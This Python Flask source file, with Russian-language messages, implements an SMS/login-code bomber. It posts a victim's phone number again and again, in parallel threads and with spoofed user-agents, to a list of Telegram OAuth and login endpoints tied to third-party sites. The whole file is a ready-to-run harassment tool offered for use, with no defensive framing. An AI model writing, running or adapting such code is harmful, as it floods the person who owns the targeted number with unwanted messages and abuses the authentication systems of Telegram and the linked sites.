from flask import Flask, render_template, request
import requests
import fake_useragent
import threading
import pyfiglet
from termcolor import colored
import colorama

colorama.init()

app = Flask(__name__)

# Здесь будет логика отправки запросов
def send_request_to_url(url, phone_number, headers, results):
    try:
        data = {'phone': phone_number}
        response = requests.post(url, headers=headers, data=data)
        results.append(f"Успешно отправлено на: {url} (Статус: {response.status_code})")
    except Exception as e:
        results.append(f"Ошибка при отправке на {url}: {e}")

def send_requests_web(phone_number, repeat_count):
    urls = [
        'https://oauth.telegram.org/auth/request?bot_id=1852523856&origin=https%3A%2F%2Fcabinet.presscode.app&embed=1&return_to=https%3A%2F%2Fcabinet.presscode.app%2Flogin',
        'https://translations.telegram.org/auth/request',
        'https://oauth.telegram.org/auth?bot_id=5444323279&origin=https%3A%2F%2Ffragment.com&request_access=write&return_to=https%3A%2F%2Ffragment.com%2F',
        'https://oauth.telegram.org/auth/request?bot_id=1199558236&origin=https%3A%2F%2Fbot-t.com&embed=1&request_access=write&return_to=https%3A%2F%2Fbot-t.com%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=1093384146&origin=https%3A%2F%2Foff-bot.ru&embed=1&request_access=write&return_to=https%3A%2F%2Foff-bot.ru%2Fregister%2Fconnected-accounts%2Fsmodders_telegram%2F%3Fsetup%3D1',
        'https://oauth.telegram.org/auth/request?bot_id=466141824&origin=https%3A%2F%2Fmipped.com&embed=1&request_access=write&return_to=https%3A%2F%2Fmipped.com%2Ff%2Fregister%2Fconnected-accounts%2Fsmodders_telegram%2F%3Fsetup%3D1',
        'https://oauth.telegram.org/auth/request?bot_id=5463728243&origin=https%3A%2F%2Fwww.spot.uz&return_to=https%3A%2F%2Fwww.spot.uz%2Fru%2F2022%2F04%2F29%2Fyoto%2F%23',
        'https://oauth.telegram.org/auth/request?bot_id=1733143901&origin=https%3A%2F%2Ftbiz.pro&embed=1&request_access=write&return_to=https%3A%2F%2Ftbiz.pro%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=319709511&origin=https%3A%2F%2Ftelegrambot.biz&embed=1&return_to=https%3A%2F%2Ftelegrambot.biz%2F',
        'https://oauth.telegram.org/auth/request?bot_id=1199558236&origin=https%3A%2F%2Fbot-t.com&embed=1&return_to=https%3A%%2Fbot-t.com%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=1803424014&origin=https%3A%2F%2Fru.telegram-store.com&embed=1&request_access=write&return_to=https%3A%2F%2Fru.telegram-store.com%2Fcatalog%2Fsearch',
        'https://oauth.telegram.org/auth/request?bot_id=210944655&origin=https%3A%2F%2Fcombot.org&embed=1&request_access=write&return_to=https%3A%2F%2Fcombot.org%2Flogin',
        'https://my.telegram.org/auth/send_password'
    ]
    all_results = []

    for i in range(repeat_count):
        cycle_results = []
        threads = []
        user_agent = fake_useragent.UserAgent().random
        headers = {'user-agent': user_agent}
        for url in urls:
            thread = threading.Thread(target=send_request_to_url, args=(url, phone_number, headers, cycle_results))
            threads.append(thread)
            thread.start()
        
        for thread in threads:
            thread.join()
        all_results.append(f"Цикл {i + 1}/{repeat_count} завершен.")
        all_results.extend(cycle_results)
    return all_results

@app.route('/', methods=['GET', 'POST'])
def index():
    results = []
    if request.method == 'POST':
        phone_number = request.form['phone_number']
        repeat_count = int(request.form.get('repeat_count', 3))
        results = send_requests_web(phone_number, repeat_count)
    return render_template('index.html', results=results)

if __name__ == '__main__':
    app.run(debug=True)